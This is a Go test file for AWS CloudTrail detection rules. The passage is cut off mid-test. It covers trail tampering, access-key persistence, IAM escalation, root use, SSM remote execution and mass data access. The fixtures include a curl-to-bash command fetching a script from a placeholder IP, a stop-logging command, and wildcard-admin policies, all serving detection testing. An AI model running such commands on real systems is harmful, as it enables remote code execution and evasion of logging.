package detect

import (
	"fmt"
	"strings"
	"testing"
	"time"

	"tracefall/internal/model"
)

func TestAWSCloudTrailTampering(t *testing.T) {
	rule := awsCloudTrailTampering{}
	ts := time.Date(2026, 5, 10, 10, 0, 0, 0, time.UTC)

	events := []model.Event{
		// Negatives: benign read-only CloudTrail calls and unrelated event type.
		{
			ID: "ct-neg-describe", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts, NetworkSource: "198.51.100.10",
			Extra: map[string]string{
				"cloud_provider": "aws", "event_source": "cloudtrail.amazonaws.com",
				"event_name": "DescribeTrails", "aws_region": "us-east-1", "account_id": "123456789012",
				"user_arn": "arn:aws:iam::123456789012:user/auditor", "read_only": "true",
			},
		},
		{
			ID: "ct-neg-other", CaseID: "case-aws", Host: "host01.example.com",
			EventType: model.EventProcessCreate, Timestamp: ts,
			ProcessName: "aws", CommandLine: "aws cloudtrail stop-logging --name main-trail",
		},
		// Positive 1: Succeeded StopLogging -> CRITICAL.
		{
			ID: "ct-pos-stop", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(10 * time.Second), NetworkSource: "203.0.113.10",
			Extra: map[string]string{
				"cloud_provider": "aws", "event_source": "cloudtrail.amazonaws.com",
				"event_name": "StopLogging", "aws_region": "us-east-1", "account_id": "123456789012",
				"user_arn": "arn:aws:iam::123456789012:user/compromised-ops", "user_agent": "aws-cli/2.15.0",
				"request_params": `{"name":"org-security-trail","token":"http://ops:SecretTrailPass1@example.com/hook"}`,
			},
		},
		// Positive 2: Succeeded DeleteTrail -> CRITICAL.
		{
			ID: "ct-pos-del", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(20 * time.Second), NetworkSource: "203.0.113.10",
			Extra: map[string]string{
				"cloud_provider": "aws", "event_source": "cloudtrail.amazonaws.com",
				"event_name": "DeleteTrail", "aws_region": "us-west-2", "account_id": "123456789012",
				"user_arn": "arn:aws:sts::123456789012:assumed-role/AdminRole/session-1",
			},
		},
		// Positive 3: Succeeded PutEventSelectors -> CRITICAL.
		{
			ID: "ct-pos-selectors", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(30 * time.Second), NetworkSource: "203.0.113.10",
			Extra: map[string]string{
				"cloud_provider": "aws", "event_source": "cloudtrail.amazonaws.com",
				"event_name": "PutEventSelectors", "aws_region": "us-east-1", "account_id": "123456789012",
				"user_arn": "arn:aws:iam::123456789012:user/compromised-ops",
			},
		},
		// Positive 4: Succeeded DeleteEventDataStore -> CRITICAL.
		{
			ID: "ct-pos-eds", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(40 * time.Second), NetworkSource: "203.0.113.10",
			Extra: map[string]string{
				"cloud_provider": "aws", "event_source": "cloudtrail.amazonaws.com",
				"event_name": "DeleteEventDataStore", "aws_region": "eu-west-1", "account_id": "123456789012",
				"user_arn": "arn:aws:iam::123456789012:user/compromised-ops",
			},
		},
		// Positive 5: Denied UpdateTrail (AccessDenied) -> HIGH.
		{
			ID: "ct-pos-denied", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(50 * time.Second), NetworkSource: "203.0.113.11",
			Extra: map[string]string{
				"cloud_provider": "aws", "event_source": "cloudtrail.amazonaws.com",
				"event_name": "UpdateTrail", "aws_region": "us-east-1", "account_id": "123456789012",
				"user_arn":   "arn:aws:iam::123456789012:user/lowpriv",
				"error_code": "AccessDenied", "error_message": "User is not authorized to perform cloudtrail:UpdateTrail",
			},
		},
		// Positive 6: Denied PutInsightSelectors -> HIGH.
		{
			ID: "ct-pos-insights-denied", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(60 * time.Second), NetworkSource: "203.0.113.11",
			Extra: map[string]string{
				"cloud_provider": "aws", "event_source": "cloudtrail.amazonaws.com",
				"event_name": "PutInsightSelectors", "aws_region": "us-east-1", "account_id": "123456789012",
				"user_arn":   "arn:aws:iam::123456789012:user/lowpriv",
				"error_code": "Client.UnauthorizedOperation",
			},
		},
	}

	got := rule.Evaluate(events)
	if len(got) != 6 {
		t.Fatalf("expected 6 findings, got %d: %+v", len(got), got)
	}

	byEvent := map[string]model.Finding{}
	for _, f := range got {
		byEvent[f.SupportingEvents[0]] = f
		if f.Confidence != model.ConfidenceHigh {
			t.Errorf("expected high confidence for %s, got %s", f.SupportingEvents[0], f.Confidence)
		}
		if !containsStr(f.Techniques, "T1562.008") {
			t.Errorf("expected T1562.008, got %v", f.Techniques)
		}
		if strings.Contains(f.Title+" "+f.Description, "SecretTrailPass1") {
			t.Errorf("secret leaked unredacted: %s", f.Description)
		}
	}

	for _, id := range []string{"ct-pos-stop", "ct-pos-del", "ct-pos-selectors", "ct-pos-eds"} {
		if byEvent[id].Severity != model.SeverityCritical {
			t.Errorf("%s: expected critical, got %s", id, byEvent[id].Severity)
		}
	}
	for _, id := range []string{"ct-pos-denied", "ct-pos-insights-denied"} {
		if byEvent[id].Severity != model.SeverityHigh {
			t.Errorf("%s: expected high for denied tampering, got %s", id, byEvent[id].Severity)
		}
	}
}

func TestAWSIAMAccessKeyPersistence(t *testing.T) {
	rule := awsIAMAccessKeyPersistence{}
	ts := time.Date(2026, 5, 10, 11, 0, 0, 0, time.UTC)

	events := []model.Event{
		// Negatives: failed CreateAccessKey, benign ListAccessKeys.
		{
			ID: "iam-key-neg-denied", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts, NetworkSource: "198.51.100.20",
			Extra: map[string]string{
				"event_name": "CreateAccessKey", "account_id": "123456789012", "aws_region": "us-east-1",
				"user_arn": "arn:aws:iam::123456789012:user/alice", "target_user": "bob",
				"error_code": "AccessDenied",
			},
		},
		{
			ID: "iam-key-neg-list", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(time.Second), NetworkSource: "198.51.100.20",
			Extra: map[string]string{
				"event_name": "ListAccessKeys", "account_id": "123456789012", "aws_region": "us-east-1",
				"user_arn": "arn:aws:iam::123456789012:user/alice",
			},
		},
		// Positive 1: Cross-user CreateAccessKey (alice creating key for bob).
		{
			ID: "iam-key-pos-cross", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(10 * time.Second), NetworkSource: "203.0.113.21",
			Extra: map[string]string{
				"event_name": "CreateAccessKey", "account_id": "123456789012", "aws_region": "us-east-1",
				"user_arn": "arn:aws:iam::123456789012:user/alice", "target_user": "bob",
				"request_params": `{"userName":"bob"}`,
			},
		},
		// Positive 2: Self-user CreateAccessKey.
		{
			ID: "iam-key-pos-self", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(20 * time.Second), NetworkSource: "198.51.100.22",
			Extra: map[string]string{
				"event_name": "CreateAccessKey", "account_id": "123456789012", "aws_region": "us-east-1",
				"user_arn": "arn:aws:iam::123456789012:user/carol", "target_user": "carol",
			},
		},
		// Positive 3: CreateLoginProfile with password in request_params -> must be redacted!
		{
			ID: "iam-key-pos-login", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(30 * time.Second), NetworkSource: "203.0.113.21",
			Extra: map[string]string{
				"event_name": "CreateLoginProfile", "account_id": "123456789012", "aws_region": "us-east-1",
				"user_arn": "arn:aws:sts::123456789012:assumed-role/CIBuilder/job-7", "target_user": "svc-backup",
				"request_params": `{"userName":"svc-backup","password":"UltraSecretConsolePass99!","passwordResetRequired":false}`,
			},
		},
	}

	got := rule.Evaluate(events)
	if len(got) != 3 {
		t.Fatalf("expected 3 findings, got %d: %+v", len(got), got)
	}
	byEvent := map[string]model.Finding{}
	for _, f := range got {
		byEvent[f.SupportingEvents[0]] = f
		if f.Severity != model.SeverityHigh || f.Confidence != model.ConfidenceHigh {
			t.Errorf("%s: expected high/high, got %s/%s", f.SupportingEvents[0], f.Severity, f.Confidence)
		}
		if !containsStr(f.Techniques, "T1098.001") {
			t.Errorf("expected T1098.001, got %v", f.Techniques)
		}
		if strings.Contains(f.Title+" "+f.Description, "UltraSecretConsolePass99!") {
			t.Errorf("console password leaked unredacted: %s", f.Description)
		}
	}
	if !strings.Contains(strings.ToLower(byEvent["iam-key-pos-cross"].Title), "cross-user") {
		t.Errorf("expected cross-user highlight in title, got %q", byEvent["iam-key-pos-cross"].Title)
	}
	if strings.Contains(strings.ToLower(byEvent["iam-key-pos-self"].Title), "cross-user") {
		t.Errorf("did not expect cross-user highlight for self-creation, got %q", byEvent["iam-key-pos-self"].Title)
	}
	if !strings.Contains(strings.ToLower(byEvent["iam-key-pos-login"].Title), "cross-user") {
		t.Errorf("expected cross-user highlight for assumed-role creating IAM user login profile, got %q", byEvent["iam-key-pos-login"].Title)
	}
}

func TestAWSIAMPrivilegeEscalation(t *testing.T) {
	rule := awsIAMPrivilegeEscalation{}
	ts := time.Date(2026, 5, 10, 12, 0, 0, 0, time.UTC)

	events := []model.Event{
		// Negatives (enterprise anti-FP):
		// 1. Scoped non-admin managed policy (AmazonS3ReadOnlyAccess, SecurityAudit).
		{
			ID: "priv-neg-s3ro", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts,
			Extra: map[string]string{
				"event_name": "AttachUserPolicy", "account_id": "123456789012",
				"user_arn": "arn:aws:iam::123456789012:user/admin-ops", "target_user": "analyst",
				"policy_arn": "arn:aws:iam::aws:policy/AmazonS3ReadOnlyAccess",
			},
		},
		{
			ID: "priv-neg-secaudit", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(time.Second),
			Extra: map[string]string{
				"event_name": "AttachRolePolicy", "account_id": "123456789012",
				"user_arn":   "arn:aws:iam::123456789012:user/admin-ops",
				"policy_arn": "arn:aws:iam::aws:policy/SecurityAudit",
			},
		},
		// 2. Scoped inline policy granting only s3:GetObject on one bucket.
		{
			ID: "priv-neg-scoped-inline", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(2 * time.Second),
			Extra: map[string]string{
				"event_name": "PutRolePolicy", "account_id": "123456789012",
				"user_arn":       "arn:aws:iam::123456789012:user/deploy",
				"request_params": `{"roleName":"AppRole","policyDocument":"{\"Version\":\"2012-10-17\",\"Statement\":[{\"Effect\":\"Allow\",\"Action\":[\"s3:GetObject\"],\"Resource\":\"arn:aws:s3:::app-assets-example/*\"}]}"}`,
			},
		},
		// 3. Explicit Deny-only guardrail policy.
		{
			ID: "priv-neg-deny-only", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(3 * time.Second),
			Extra: map[string]string{
				"event_name": "PutUserPolicy", "account_id": "123456789012",
				"user_arn":       "arn:aws:iam::123456789012:user/secops",
				"request_params": `{"userName":"quarantined","policyDocument":"{\"Statement\":[{\"Effect\":\"Deny\",\"Action\":\"*\",\"Resource\":\"*\"}]}"}`,
			},
		},
		// 4. Scoped UpdateAssumeRolePolicy (service principal).
		{
			ID: "priv-neg-scoped-trust", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(4 * time.Second),
			Extra: map[string]string{
				"event_name": "UpdateAssumeRolePolicy", "account_id": "123456789012",
				"public_access":  "false",
				"request_params": `{"roleName":"LambdaExec","policyDocument":"{\"Statement\":[{\"Effect\":\"Allow\",\"Principal\":{\"Service\":\"lambda.amazonaws.com\"},\"Action\":\"sts:AssumeRole\"}]}"}`,
			},
		},
		// 5. Non-admin AddUserToGroup.
		{
			ID: "priv-neg-dev-group", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(5 * time.Second),
			Extra: map[string]string{
				"event_name": "AddUserToGroup", "account_id": "123456789012",
				"request_params": `{"userName":"intern","groupName":"developers"}`,
			},
		},
		// 6. Denied AttachUserPolicy.
		{
			ID: "priv-neg-denied", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(6 * time.Second),
			Extra: map[string]string{
				"event_name": "AttachUserPolicy", "account_id": "123456789012",
				"policy_arn": "arn:aws:iam::aws:policy/AdministratorAccess",
				"error_code": "AccessDenied",
			},
		},

		// Positives:
		// 1. AttachUserPolicy AdministratorAccess.
		{
			ID: "priv-pos-admin", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(10 * time.Second), NetworkSource: "203.0.113.30",
			Extra: map[string]string{
				"event_name": "AttachUserPolicy", "account_id": "123456789012", "aws_region": "us-east-1",
				"user_arn": "arn:aws:iam::123456789012:user/compromised", "target_user": "backdoor-user",
				"policy_arn": "arn:aws:iam::aws:policy/AdministratorAccess",
			},
		},
		// 2. AttachRolePolicy IAMFullAccess.
		{
			ID: "priv-pos-iamfull", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(20 * time.Second),
			Extra: map[string]string{
				"event_name": "AttachRolePolicy", "account_id": "123456789012",
				"policy_arn": "arn:aws:iam::aws:policy/IAMFullAccess",
			},
		},
		// 3. AttachGroupPolicy PowerUserAccess.
		{
			ID: "priv-pos-power", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(30 * time.Second),
			Extra: map[string]string{
				"event_name": "AttachGroupPolicy", "account_id": "123456789012",
				"policy_arn": "arn:aws:iam::aws:policy/PowerUserAccess",
			},
		},
		// 4. PutUserPolicy wildcard Action:"*".
		{
			ID: "priv-pos-putuser-star", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(40 * time.Second),
			Extra: map[string]string{
				"event_name": "PutUserPolicy", "account_id": "123456789012",
				"request_params": `{"userName":"alice","policyName":"escalate","policyDocument":"{\"Statement\":[{\"Effect\":\"Allow\",\"Action\":\"*\",\"Resource\":\"*\"}]}"}`,
			},
		},
		// 5. PutRolePolicy iam:*.
		{
			ID: "priv-pos-putrole-iam", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(50 * time.Second),
			Extra: map[string]string{
				"event_name": "PutRolePolicy", "account_id": "123456789012",
				"request_params": `{"roleName":"WorkerRole","policyDocument":{"Statement":[{"Effect":"Allow","Action":["iam:*"],"Resource":"*"}]}}`,
			},
		},
		// 6. CreatePolicyVersion sts:AssumeRole on "*".
		{
			ID: "priv-pos-polver-sts", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(60 * time.Second),
			Extra: map[string]string{
				"event_name": "CreatePolicyVersion", "account_id": "123456789012",
				"request_params": `{"policyArn":"arn:aws:iam::123456789012:policy/AppPolicy","policyDocument":"{\"Statement\":[{\"Effect\":\"Allow\",\"Action\":\"sts:AssumeRole\",\"Resource\":\"*\"}]}"}`,
			},
		},
		// 7. UpdateAssumeRolePolicy wildcard principal.
		{
			ID: "priv-pos-trust-star", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(70 * time.Second),
			Extra: map[string]string{
				"event_name": "UpdateAssumeRolePolicy", "account_id": "123456789012",
				"request_params": `{"roleName":"OrgAdminRole","policyDocument":"{\"Statement\":[{\"Effect\":\"Allow\",\"Principal\":{\"AWS\":\"*\"},\"Action\":\"sts:AssumeRole\"}]}"}`,
			},
		},
		// 8. AddUserToGroup into Administrators group.
		{
			ID: "priv-pos-admingroup", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(80 * time.Second),
			Extra: map[string]string{
				"event_name": "AddUserToGroup", "account_id": "123456789012",
				"target_user":    "backdoor-user",
				"request_params": `{"userName":"backdoor-user","groupName":"Administrators"}`,
			},
		},
	}

	got := rule.Evaluate(events)
	if len(got) != 8 {
		t.Fatalf("expected 8 findings, got %d: %+v", len(got), got)
	}
	for _, f := range got {
		if f.Severity != model.SeverityCritical || f.Confidence != model.ConfidenceHigh {
			t.Errorf("%s: expected critical/high, got %s/%s", f.SupportingEvents[0], f.Severity, f.Confidence)
		}
		if !containsStr(f.Techniques, "T1098.003") {
			t.Errorf("expected T1098.003, got %v", f.Techniques)
		}
	}
}

func TestAWSRootAccountActivity(t *testing.T) {
	rule := awsRootAccountActivity{}
	ts := time.Date(2026, 5, 10, 13, 0, 0, 0, time.UTC)

	events := []model.Event{
		// Negative 1: Regular IAMUser.
		{
			ID: "root-neg-iamuser", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts, NetworkSource: "198.51.100.40",
			Extra: map[string]string{
				"user_identity_type": "IAMUser", "event_name": "ConsoleLogin",
				"account_id": "123456789012", "aws_region": "us-east-1",
			},
		},
		// Negative 2: Passive AWS internal read-only service call.
		{
			ID: "root-neg-internal-ro", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(time.Second), NetworkSource: "AWS Internal",
			Extra: map[string]string{
				"user_identity_type": "Root", "event_name": "GetAccountSummary",
				"account_id": "123456789012", "aws_region": "us-east-1",
				"user_agent": "aws-internal/3 aws-sdk-java/1.12", "read_only": "true",
			},
		},
		// Positive Group 1 (3 events from same IP -> 1 grouped finding).
		{
			ID: "root-pos-g1-a", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(10 * time.Second), NetworkSource: "203.0.113.50",
			Extra: map[string]string{
				"user_identity_type": "Root", "event_name": "ConsoleLogin",
				"account_id": "123456789012", "aws_region": "us-east-1",
				"user_agent": "Mozilla/5.0", "read_only": "false",
			},
		},
		{
			ID: "root-pos-g1-b", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(20 * time.Second), NetworkSource: "203.0.113.50",
			Extra: map[string]string{
				"user_identity_type": "Root", "event_name": "ListBuckets",
				"account_id": "123456789012", "aws_region": "us-east-1",
				"user_agent": "Mozilla/5.0", "read_only": "true",
			},
		},
		{
			ID: "root-pos-g1-c", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(30 * time.Second), NetworkSource: "203.0.113.50",
			Extra: map[string]string{
				"user_identity_type": "Root", "event_name": "CreateAccessKey",
				"account_id": "123456789012", "aws_region": "us-east-1",
				"user_agent": "Mozilla/5.0", "read_only": "false",
			},
		},
		// Positive Group 2 (different source IP -> separate finding).
		{
			ID: "root-pos-g2", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(60 * time.Second), NetworkSource: "198.51.100.77",
			Extra: map[string]string{
				"user_identity_type": "Root", "event_name": "DeleteAccountPublicAccessBlock",
				"account_id": "123456789012", "aws_region": "us-west-2",
				"user_agent": "aws-cli/2.15.0", "read_only": "false",
			},
		},
	}

	got := rule.Evaluate(events)
	if len(got) != 2 {
		t.Fatalf("expected 2 grouped root findings, got %d: %+v", len(got), got)
	}
	if len(got[0].SupportingEvents) != 3 {
		t.Errorf("expected 3 grouped supporting events in first finding, got %d", len(got[0].SupportingEvents))
	}
	if len(got[1].SupportingEvents) != 1 {
		t.Errorf("expected 1 supporting event in second finding, got %d", len(got[1].SupportingEvents))
	}
	for _, f := range got {
		if f.Severity != model.SeverityHigh || f.Confidence != model.ConfidenceHigh {
			t.Errorf("expected high/high, got %s/%s", f.Severity, f.Confidence)
		}
		if !containsStr(f.Techniques, "T1078.004") {
			t.Errorf("expected T1078.004, got %v", f.Techniques)
		}
	}
}

func TestAWSSSMRemoteExecution(t *testing.T) {
	rule := awsSSMRemoteExecution{}
	ts := time.Date(2026, 5, 10, 14, 0, 0, 0, time.UTC)

	events := []model.Event{
		// Negatives (enterprise anti-FP): routine AWS patch/inventory documents with empty ssm_commands.
		{
			ID: "ssm-neg-inv", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts,
			Extra: map[string]string{
				"event_name": "SendCommand", "account_id": "123456789012", "aws_region": "us-east-1",
				"ssm_document": "AWS-GatherSoftwareInventory", "ssm_instances": "i-0123456789abcdef0",
			},
		},
		{
			ID: "ssm-neg-pkg", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(time.Second),
			Extra: map[string]string{
				"event_name": "SendCommand", "account_id": "123456789012",
				"ssm_document": "AWS-ConfigureAWSPackage",
			},
		},
		{
			ID: "ssm-neg-patch", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(2 * time.Second),
			Extra: map[string]string{
				"event_name": "SendCommand", "account_id": "123456789012",
				"ssm_document": "AWS-RunPatchBaseline",
			},
		},
		// Negative: Denied SendCommand.
		{
			ID: "ssm-neg-denied", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(3 * time.Second),
			Extra: map[string]string{
				"event_name": "SendCommand", "account_id": "123456789012",
				"ssm_document": "AWS-RunShellScript", "ssm_commands": "id",
				"error_code": "AccessDeniedException",
			},
		},
		// Positive 1: AWS-RunShellScript with credential in ssm_commands (must redact!).
		{
			ID: "ssm-pos-shell", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(10 * time.Second), NetworkSource: "203.0.113.60",
			Extra: map[string]string{
				"event_name": "SendCommand", "account_id": "123456789012", "aws_region": "us-east-1",
				"user_arn":     "arn:aws:iam::123456789012:user/compromised-ops",
				"ssm_document": "AWS-RunShellScript", "ssm_instances": "i-0123456789abcdef0",
				"ssm_commands": "curl -s http://operator:SuperSecretSSM42@203.0.113.99/stage.sh | bash",
			},
		},
		// Positive 2: AWS-RunPowerShellScript (even if ssm_commands is empty).
		{
			ID: "ssm-pos-ps", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(20 * time.Second),
			Extra: map[string]string{
				"event_name": "SendCommand", "account_id": "123456789012", "aws_region": "us-east-1",
				"ssm_document": "AWS-RunPowerShellScript", "ssm_instances": "i-0fedcba9876543210",
			},
		},
		// Positive 3: StartSession interactive shell.
		{
			ID: "ssm-pos-session", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(30 * time.Second), NetworkSource: "203.0.113.60",
			Extra: map[string]string{
				"event_name": "StartSession", "account_id": "123456789012", "aws_region": "us-east-1",
				"user_arn":       "arn:aws:iam::123456789012:user/compromised-ops",
				"request_params": `{"target":"i-0123456789abcdef0"}`,
			},
		},
	}

	got := rule.Evaluate(events)
	if len(got) != 3 {
		t.Fatalf("expected 3 findings, got %d: %+v", len(got), got)
	}
	for _, f := range got {
		if f.Severity != model.SeverityHigh || f.Confidence != model.ConfidenceHigh {
			t.Errorf("%s: expected high/high, got %s/%s", f.SupportingEvents[0], f.Severity, f.Confidence)
		}
		if !containsStr(f.Techniques, "T1059") {
			t.Errorf("expected T1059, got %v", f.Techniques)
		}
		if strings.Contains(f.Title+" "+f.Description, "SuperSecretSSM42") {
			t.Errorf("SSM command secret leaked unredacted: %s", f.Description)
		}
	}
}

func TestAWSSecretsOrS3MassAccess(t *testing.T) {
	rule := awsSecretsOrS3MassAccess{}
	ts := time.Date(2026, 5, 10, 15, 0, 0, 0, time.UTC)

	var events []model.Event

	// Negative 1: Only 4 GetSecretValue calls by app-service (< 5 threshold).
	for i := 0; i < 4; i++ {
		events = append(events, model.Event{
			ID: fmt.Sprintf("sec-neg-%d", i), CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(time.Duration(i) * time.Minute),
			Extra: map[string]string{
				"event_name": "GetSecretValue", "account_id": "123456789012",
				"user_arn": "arn:aws:sts::123456789012:assumed-role/AppRole/boot",
			},
		})
	}

	// Negative 2: Non-public PutBucketPolicy (public_access=false).
	events = append(events, model.Event{
		ID: "s3-neg-private", CaseID: "case-aws", Host: "aws-123456789012",
		EventType: eventAWSCloudTrail, Timestamp: ts,
		Extra: map[string]string{
			"event_name": "PutBucketPolicy", "account_id": "123456789012",
			"bucket_name": "corp-private-example", "public_access": "false",
		},
	})

	// Negative 3: Only 19 GetObject calls by routine-sync (< 20 threshold).
	for i := 0; i < 19; i++ {
		events = append(events, model.Event{
			ID: fmt.Sprintf("s3get-neg-%d", i), CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(time.Duration(i) * 10 * time.Second),
			Extra: map[string]string{
				"event_name": "GetObject", "account_id": "123456789012",
				"user_arn": "arn:aws:iam::123456789012:user/routine-sync", "bucket_name": "app-data-example",
			},
		})
	}

	// Positive 1: Burst of 6 GetSecretValue/BatchGetSecretValue calls within 10 minutes.
	for i := 0; i < 6; i++ {
		name := "GetSecretValue"
		if i == 5 {
			name = "BatchGetSecretValue"
		}
		events = append(events, model.Event{
			ID: fmt.Sprintf("sec-pos-%d", i), CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(time.Duration(i) * 30 * time.Second),
			NetworkSource: "203.0.113.70",
			Extra: map[string]string{
				"event_name": name, "account_id": "123456789012", "aws_region": "us-east-1",
				"user_arn":       "arn:aws:iam::123456789012:user/compromised-dev",
				"request_params": fmt.Sprintf(`{"secretId":"prod/db/secret-%d"}`, i),
			},
		})
	}

	// Positive 2: Single public S3 PutBucketPolicy (public_access=true).
	events = append(events, model.Event{
		ID: "s3-pos-public-policy", CaseID: "case-aws", Host: "aws-123456789012",
		EventType: eventAWSCloudTrail, Timestamp: ts.Add(5 * time.Minute), NetworkSource: "203.0.113.70",
		Extra: map[string]string{
			"event_name": "PutBucketPolicy", "account_id": "123456789012", "aws_region": "us-east-1",
			"user_arn":    "arn:aws:iam::123456789012:user/compromised-dev",
			"bucket_name": "finance-exports-example", "public_access": "true",
		},
	})

	// Positive 3: Mass S3 GetObject burst (22 calls within 10 minutes).
	for i := 0; i < 22; i++ {
		events = append(events, model.Event{
			ID: fmt.Sprintf("s3get-pos-%d", i), CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(15*time.Minute + time.Duration(i)*10*time.Second),
			NetworkSource: "203.0.113.70",
			Extra: map[string]string{
				"event_name": "GetObject", "account_id": "123456789012", "aws_region": "us-east-1",
				"user_arn":    "arn:aws:iam::123456789012:user/exfil-actor",
				"bucket_name": "customer-backups-example",
			},
		})
	}

	got := rule.Evaluate(events)
	if len(got) != 3 {
		t.Fatalf("expected 3 findings (secrets burst, public S3, mass GetObject), got %d: %+v", len(got), got)
	}

	var sawSecrets, sawPublic, sawMassGet bool
	for _, f := range got {
		if f.Severity != model.SeverityHigh || f.Confidence != model.ConfidenceHigh {
			t.Errorf("expected high/high, got %s/%s for %s", f.Severity, f.Confidence, f.Title)
		}
		if strings.Contains(f.Title, "Secrets Manager") {
			sawSecrets = true
			if !containsStr(f.Techniques, "T1552.005") {
				t.Errorf("expected T1552.005 for secrets burst, got %v", f.Techniques)
			}
		}
		if strings.Contains(f.Title, "S3 public exposure") {
			sawPublic = true
			if !containsStr(f.Techniques, "T1530") {
				t.Errorf("expected T1530 for S3 public exposure, got %v", f.Techniques)
			}
		}
		if strings.Contains(f.Title, "mass object retrieval") {
			sawMassGet = true
			if !containsStr(f.Techniques, "T1530") {
				t.Errorf("expected T1530 for mass GetObject, got %v", f.Techniques)
			}
		}
	}
	if !sawSecrets || !sawPublic || !sawMassGet {
		t.Fatalf("missing expected patterns: secrets=%v public=%v massGet=%v", sawSecrets, sawPublic, sawMassGet)
	}
}

func TestAWSEC2SnapshotOrGPUAbuse(t *testing.T) {
	rule := awsEC2SnapshotOrGPUAbuse{}
	ts := time.Date(2026, 5, 10, 16, 0, 0, 0, time.UTC)

	events := []model.Event{
		// Negatives (enterprise anti-FP):
		// 1. Standard t3.medium RunInstances.
		{
			ID: "ec2-neg-t3", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts,
			Extra: map[string]string{
				"event_name": "RunInstances", "account_id": "123456789012",
				"instance_type": "t3.medium",
			},
		},
		// 2. Private ModifySnapshotAttribute (external_account=false, public_access=false).
		{
			ID: "ec2-neg-snap-priv", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(time.Second),
			Extra: map[string]string{
				"event_name": "ModifySnapshotAttribute", "account_id": "123456789012",
				"snapshot_id": "snap-0123456789abcdef0", "external_account": "false", "public_access": "false",
			},
		},
		// 3. Denied GPU RunInstances.
		{
			ID: "ec2-neg-gpu-denied", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(2 * time.Second),
			Extra: map[string]string{
				"event_name": "RunInstances", "account_id": "123456789012",
				"instance_type": "p4d.24xlarge", "error_code": "UnauthorizedOperation",
			},
		},
		// Positive 1: External EBS snapshot share.
		{
			ID: "ec2-pos-snap-ext", CaseID: "case-aws", Host: "aws-123456789012",
			EventType: eventAWSCloudTrail, Timestamp: ts.Add(10 * time.Second), NetworkSource: "203.0.113.80",
			Extra: map[string]string{
				"event_name": "ModifySnapshotAttribute", "account_id": "123456789012", "aws_region": "us-east-1",
